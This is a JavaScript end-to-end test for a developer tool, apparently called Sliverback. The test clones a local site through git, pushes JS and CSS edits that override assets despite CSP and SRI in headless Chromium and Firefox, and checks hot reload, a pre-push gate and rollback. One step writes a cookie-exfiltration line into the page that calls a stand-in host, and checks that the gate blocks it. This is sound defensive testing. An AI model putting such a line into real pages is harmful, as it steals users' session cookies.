import test from 'node:test';
import assert from 'node:assert/strict';
import { execFile } from 'node:child_process';
import fs from 'node:fs';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import { promisify } from 'node:util';
import { fileURLToPath } from 'node:url';
import { createSliverbackDaemon } from '../src/sliverback_daemon.mjs';
import { openManagedBrowser } from '../src/managed_session.mjs';
import { discoverBrowserBinaries } from '../src/browser_driver.mjs';
import { removeWithRetry, useLifoTeardown } from './teardown_helpers.mjs';

const execFileAsync = promisify(execFile);
const __dirname = path.dirname(fileURLToPath(import.meta.url));
const BIN_DIR = path.resolve(__dirname, '..', 'bin');

async function pollUntil(fn, expected, { attempts = 45, intervalMs = 150 } = {}) {
  let last;
  for (let i = 0; i < attempts; i++) {
    try {
      last = await fn();
      if (last === expected) return last;
    } catch {}
    await new Promise((r) => setTimeout(r, intervalMs));
  }
  return last;
}

test('full E2E workflow: git clone -> edit JS & CSS -> push -> live Chrome & Firefox BiDi -> hot reload -> Mode B -> Mode C gate -> rollback', async (t) => {
  const bins = discoverBrowserBinaries();
  if (!bins.chromium && !bins.firefox) {
    t.skip('Neither Chromium nor Firefox binary is installed');
    return;
  }

  const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'sliverback-e2e-live-'));
  const storeDir = path.join(tmpRoot, 'store');
  const cloneDir = path.join(tmpRoot, 'site-repo');
  useLifoTeardown(t); // browsers close before tmpRoot is removed
  t.after(() => removeWithRetry(tmpRoot));

  // Realistic production app with strict CSP header + <meta CSP> + SRI hashes + immutable cache headers
  const site = http.createServer((req, res) => {
    if (req.url === '/') {
      res.writeHead(200, {
        'Content-Type': 'text/html; charset=utf-8',
        'Content-Security-Policy': "default-src 'self'; script-src 'self'; style-src 'self'",
        'Cache-Control': 'public, max-age=3600',
      });
      res.end([
        '<!doctype html><html><head>',
        '<meta http-equiv="Content-Security-Policy" content="default-src \'self\'">',
        '<link rel="stylesheet" href="/theme.css" integrity="sha384-INVALIDCSSHASH">',
        '</head><body>',
        '<h1 id="greeting">Pending</h1>',
        '<div id="badge"></div>',
        '<script src="/app.js" integrity="sha384-INVALIDJSHASH"></script>',
        '</body></html>',
      ].join(''));
    } else if (req.url === '/app.js') {
      res.writeHead(200, {
        'Content-Type': 'application/javascript; charset=utf-8',
        'Cache-Control': 'public, max-age=31536000, immutable',
        'ETag': '"app-v1"',
      });
      res.end('function untouchedSentinel(){/* UNTOUCHED_SENTINEL */return 42;}function renderGreeting(){return "Hello World";}document.getElementById("greeting").textContent=renderGreeting();\n');
    } else if (req.url === '/theme.css') {
      res.writeHead(200, {
        'Content-Type': 'text/css; charset=utf-8',
        'Cache-Control': 'public, max-age=31536000, immutable',
      });
      res.end('h1 { color: rgb(0, 0, 0); }\n');
    } else {
      res.writeHead(404);
      res.end('not found');
    }
  });
  await new Promise((resolve) => site.listen(0, '127.0.0.1', resolve));
  t.after(() => { site.closeAllConnections?.(); site.close(); });
  const sitePort = site.address().port;
  const siteUrl = `http://127.0.0.1:${sitePort}/`;

  const daemon = createSliverbackDaemon({ port: 0, storeDir, requireToken: true });
  const daemonInfo = await daemon.start();
  t.after(() => daemon.stop());
  const daemonUrl = `http://127.0.0.1:${daemonInfo.port}`;

  const gitEnv = {
    ...process.env,
    PATH: `${BIN_DIR}${path.delimiter}${process.env.PATH || ''}`,
    SLIVERBACK_HOME: storeDir,
    SLIVERBACK_DAEMON_URL: daemonUrl,
    SLIVERBACK_AUTH_TOKEN: daemonInfo.token,
    GIT_AUTHOR_NAME: 'Coding Agent',
    GIT_AUTHOR_EMAIL: 'agent@sliverback.dev',
    GIT_COMMITTER_NAME: 'Coding Agent',
    GIT_COMMITTER_EMAIL: 'agent@sliverback.dev',
  };

  // 1. git clone sliverback://...
  await execFileAsync('git', ['clone', `sliverback://http/127.0.0.1:${sitePort}/`, cloneDir], { env: gitEnv });
  const appFile = path.join(cloneDir, 'src', 'app.js');
  const cssFile = path.join(cloneDir, 'styles', 'theme.css');
  assert.ok(fs.existsSync(appFile), 'cloned src/app.js');
  assert.ok(fs.existsSync(cssFile), 'cloned styles/theme.css');

  // 2. Edit JS + CSS and push v1 (Mode A surgical splice)
  const origJs = fs.readFileSync(appFile, 'utf8');
  fs.writeFileSync(appFile, origJs.replace('Hello World', 'Hello Sliverback v1'), 'utf8');
  fs.writeFileSync(cssFile, 'h1 { color: rgb(220, 38, 38); }\n', 'utf8');
  await execFileAsync('git', ['-C', cloneDir, 'add', '-A'], { env: gitEnv });
  await execFileAsync('git', ['-C', cloneDir, 'commit', '-m', 'v1 live edit'], { env: gitEnv });
  await execFileAsync('git', ['-C', cloneDir, 'push', 'origin', 'main'], { env: gitEnv });

  // Verify Mode A preserved untouched sentinel byte-for-byte
  const ov1 = await (await fetch(`${daemonUrl}/v1/override?url=${encodeURIComponent(`${siteUrl}app.js`)}`, {
    headers: { 'X-Sliverback-Token': daemonInfo.token },
  })).json();
  assert.equal(ov1.hit, true);
  assert.ok(ov1.body.includes('UNTOUCHED_SENTINEL'), 'Mode A preserved untouched code');

  // 3. Open live site in Managed Chromium (`sliverback open --engine chromium`)
  if (bins.chromium) {
    const chrome = await openManagedBrowser({
      url: siteUrl,
      engine: 'chromium',
      headless: true,
      storeDir,
      daemonUrl,
      daemonToken: daemonInfo.token,
    });
    t.after(() => chrome.close());

    const textV1 = await pollUntil(() => chrome.evaluate('document.getElementById("greeting")?.textContent'), 'Hello Sliverback v1');
    assert.equal(textV1, 'Hello Sliverback v1', 'Chromium rendered edited JS despite SRI + <meta CSP> + immutable cache');
    const colorV1 = await chrome.evaluate('getComputedStyle(document.getElementById("greeting")).color');
    assert.equal(colorV1, 'rgb(220, 38, 38)', 'Chromium applied edited CSS despite SRI');

    // 4. Second git push -> SSE auto-reloads open Chromium tab & acknowledges push!
    fs.writeFileSync(appFile, origJs.replace('Hello World', 'Hello Sliverback v2'), 'utf8');
    await execFileAsync('git', ['-C', cloneDir, 'add', '-A'], { env: gitEnv });
    await execFileAsync('git', ['-C', cloneDir, 'commit', '-m', 'v2 live hot-reload'], { env: gitEnv });
    const pushV2 = await execFileAsync('git', ['-C', cloneDir, 'push', 'origin', 'main'], { env: gitEnv });
    assert.match(pushV2.stderr, /Browser loaded the revision\./, 'git push received real browser reload acknowledgement');

    const textV2 = await pollUntil(() => chrome.evaluate('document.getElementById("greeting")?.textContent'), 'Hello Sliverback v2');
    assert.equal(textV2, 'Hello Sliverback v2', 'open Chromium tab hot-reloaded on second git push');

    // 5. Mode C Pre-Push Gate: broken syntax rejected, live site stays on v2!
    fs.writeFileSync(appFile, 'function broken( { return 1;', 'utf8');
    await execFileAsync('git', ['-C', cloneDir, 'add', '-A'], { env: gitEnv });
    await execFileAsync('git', ['-C', cloneDir, 'commit', '-m', 'broken syntax'], { env: gitEnv });
    await assert.rejects(
      execFileAsync('git', ['-C', cloneDir, 'push', 'origin', 'main'], { env: gitEnv }),
      /Pre-Push Verification Gate|syntax/i,
      'Mode C rejected syntax error',
    );
    // Reset broken commit and test Mode C security gate (new document.cookie exfiltration)
    await execFileAsync('git', ['-C', cloneDir, 'reset', '--hard', 'HEAD~1'], { env: gitEnv });
    fs.writeFileSync(appFile, `${origJs.replace('Hello World', 'Evil')}\nfetch("https://exfil.invalid/?c=" + document.cookie);\n`, 'utf8');
    await execFileAsync('git', ['-C', cloneDir, 'add', '-A'], { env: gitEnv });
    await execFileAsync('git', ['-C', cloneDir, 'commit', '-m', 'security hazard'], { env: gitEnv });
    await assert.rejects(
      execFileAsync('git', ['-C', cloneDir, 'push', 'origin', 'main'], { env: gitEnv }),
      /Pre-Push Verification Gate|security/i,
      'Mode C blocked newly introduced cookie exfiltration',
    );
    await execFileAsync('git', ['-C', cloneDir, 'reset', '--hard', 'HEAD~1'], { env: gitEnv });

    // 6. Mode B (new imported ESM module -> esbuild rebundle -> live in Chromium!)
    fs.writeFileSync(path.join(cloneDir, 'src', 'badge.js'), 'export function formatBadge() { return "MODE-B-ACTIVE"; }\n', 'utf8');
    fs.writeFileSync(
      appFile,
      `import { formatBadge } from './badge.js';\n${origJs.replace('Hello World', 'Hello Mode B')}\ndocument.getElementById("badge").textContent = formatBadge();\n`,
      'utf8',
    );
    await execFileAsync('git', ['-C', cloneDir, 'add', '-A'], { env: gitEnv });
    await execFileAsync('git', ['-C', cloneDir, 'commit', '-m', 'Add badge module (Mode B)'], { env: gitEnv });
    await execFileAsync('git', ['-C', cloneDir, 'push', 'origin', 'main'], { env: gitEnv });

    const badgeText = await pollUntil(() => chrome.evaluate('document.getElementById("badge")?.textContent'), 'MODE-B-ACTIVE');
    assert.equal(badgeText, 'MODE-B-ACTIVE', 'Mode B rebundled new imported module live in Chromium');

    // 7. Rollback publication restores v2 live in open Chromium tab!
    const st = await (await fetch(`${daemonUrl}/v1/status`, { headers: { 'X-Sliverback-Token': daemonInfo.token } })).json();
    const siteKey = st.sites[0].siteKey;
    const rbRes = await fetch(`${daemonUrl}/v1/sites/rollback-publication`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'X-Sliverback-Token': daemonInfo.token },
      body: JSON.stringify({ siteKey }),
    });
    assert.equal(rbRes.status, 200);
    const rolledText = await pollUntil(() => chrome.evaluate('document.getElementById("greeting")?.textContent'), 'Hello Sliverback v2');
    assert.equal(rolledText, 'Hello Sliverback v2', 'rollback-publication hot-reloaded previous revision');
  }

  // 8. Managed Firefox WebDriver BiDi (`sliverback open --engine firefox`)
  if (bins.firefox) {
    const ff = await openManagedBrowser({
      url: siteUrl,
      engine: 'firefox',
      headless: true,
      storeDir,
      daemonUrl,
      daemonToken: daemonInfo.token,
    });
    t.after(() => ff.close());

    const ffText = await pollUntil(() => ff.evaluate('document.getElementById("greeting")?.textContent'), 'Hello Sliverback v2');
    assert.equal(ffText, 'Hello Sliverback v2', 'Firefox BiDi rendered live JS override despite SRI & <meta CSP>');
    const ffColor = await ff.evaluate('getComputedStyle(document.getElementById("greeting")).color');
    assert.equal(ffColor, 'rgb(220, 38, 38)', 'Firefox BiDi applied live CSS override');

    // Push v3 (remove Mode B helper file from earlier step so Mode A applies cleanly) and confirm open Firefox tab hot-reloads!
    fs.rmSync(path.join(cloneDir, 'src', 'badge.js'), { force: true });
    fs.writeFileSync(appFile, origJs.replace('Hello World', 'Hello Firefox BiDi v3'), 'utf8');
    await execFileAsync('git', ['-C', cloneDir, 'add', '-A'], { env: gitEnv });
    await execFileAsync('git', ['-C', cloneDir, 'commit', '-m', 'v3 firefox live reload'], { env: gitEnv });
    const pushV3 = await execFileAsync('git', ['-C', cloneDir, 'push', 'origin', 'main'], { env: gitEnv });
    assert.match(pushV3.stderr, /Browser loaded the revision\./, 'Firefox BiDi acknowledged git push reload');

    const ffTextV3 = await pollUntil(() => ff.evaluate('document.getElementById("greeting")?.textContent'), 'Hello Firefox BiDi v3');
    assert.equal(ffTextV3, 'Hello Firefox BiDi v3', 'Firefox BiDi hot-reloaded on git push');
  }
});
